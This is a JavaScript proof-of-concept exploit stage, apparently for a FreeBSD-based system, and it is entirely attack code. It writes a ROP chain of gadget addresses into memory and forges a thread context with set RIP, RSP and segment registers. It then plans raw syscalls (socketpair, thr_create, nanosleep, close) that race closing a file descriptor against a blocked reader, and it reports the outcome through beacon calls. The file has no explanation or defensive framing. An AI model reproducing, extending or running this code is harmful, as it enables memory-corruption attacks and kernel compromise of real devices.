function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

function poc_call(address, args = []) {
  return { address: address, args: args };
}

function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}

// Blocked-reader race: child loops read(FD_GUESS) on an empty socketpair end
// and stores each return; parent sleeps 1s then closes the same fd.
function poc_run() {
  const targets = native_context.targets;
  const FD_GUESS = 5;

  const ctx = malloc(0x500);
  const result = malloc(8);
  const tid_slot = malloc(8);
  const sv = malloc(16);
  const ts = malloc(16);
  const stack = malloc(0x200);
  const rbuf = malloc(16);

  for (let off = 0; off < 0x500; off += 8) write64(ctx + off, 0n);

  write64(ts, 1n);
  write64(ts + 8, 0n);

  const T = stack + 0x100;
  write64(T, targets.pop_rax);
  write64(T + 8, 3n);
  write64(T + 0x10, targets.pop_rdi);
  write64(T + 0x18, FD_GUESS);
  write64(T + 0x20, targets.pop_rsi);
  write64(T + 0x28, rbuf);
  write64(T + 0x30, targets.pop_rdx);
  write64(T + 0x38, 8n);
  write64(T + 0x40, targets.syscall_wrapper);
  write64(T + 0x48, targets.pop_rdi);
  write64(T + 0x50, result);
  write64(T + 0x58, targets.store_rax);
  write64(T + 0x60, targets.pop_rsp);
  write64(T + 0x68, T);

  write64(ctx + 0x108, 0x480n);        // magic
  write32(ctx + 0xd0, 0);              // flags
  write64(ctx + 0x110, 0x10000n);      // type
  write64(ctx + 0xc0, 0x43n);          // CS
  write64(ctx + 0x100, 0x3bn);         // SS
  write64(ctx + 0xe0, targets.pop_rax); // RIP: first pop of the loop
  write64(ctx + 0xf8, T + 8);          // RSP
  write64(ctx + 0x78, 0n);             // RAX
  write64(ctx + 0x48, 0n);             // RDI

  write64(result, 0n);
  write64(tid_slot, 0xdeaddeadn);

  const plan = [];
  plan.push(poc_syscall(135, [1, 1, 0, sv]));      // socketpair -> sv
  plan.push(poc_syscall(430, [ctx, tid_slot, 0])); // thr_create
  plan.push(poc_syscall(27, [ts, 0, 0]));           // nanosleep 1s
  plan.push(poc_syscall(6, [FD_GUESS]));           // close under the reader

  setTimeout(() => {
    try {
      const r = read64(result);
      const tid = read64(tid_slot);
      const fds = read32(sv) + ',' + read32(sv + 4);
      beacon('RACE', 'sv=' + fds + '|child=0x' + r.toString(16) +
        '|tid=0x' + tid.toString(16));
      flush_beacons();
    } catch (e) {
      beacon('RACE_ERR', String(e));
      flush_beacons();
    }
  }, 2500);

  return plan;
}
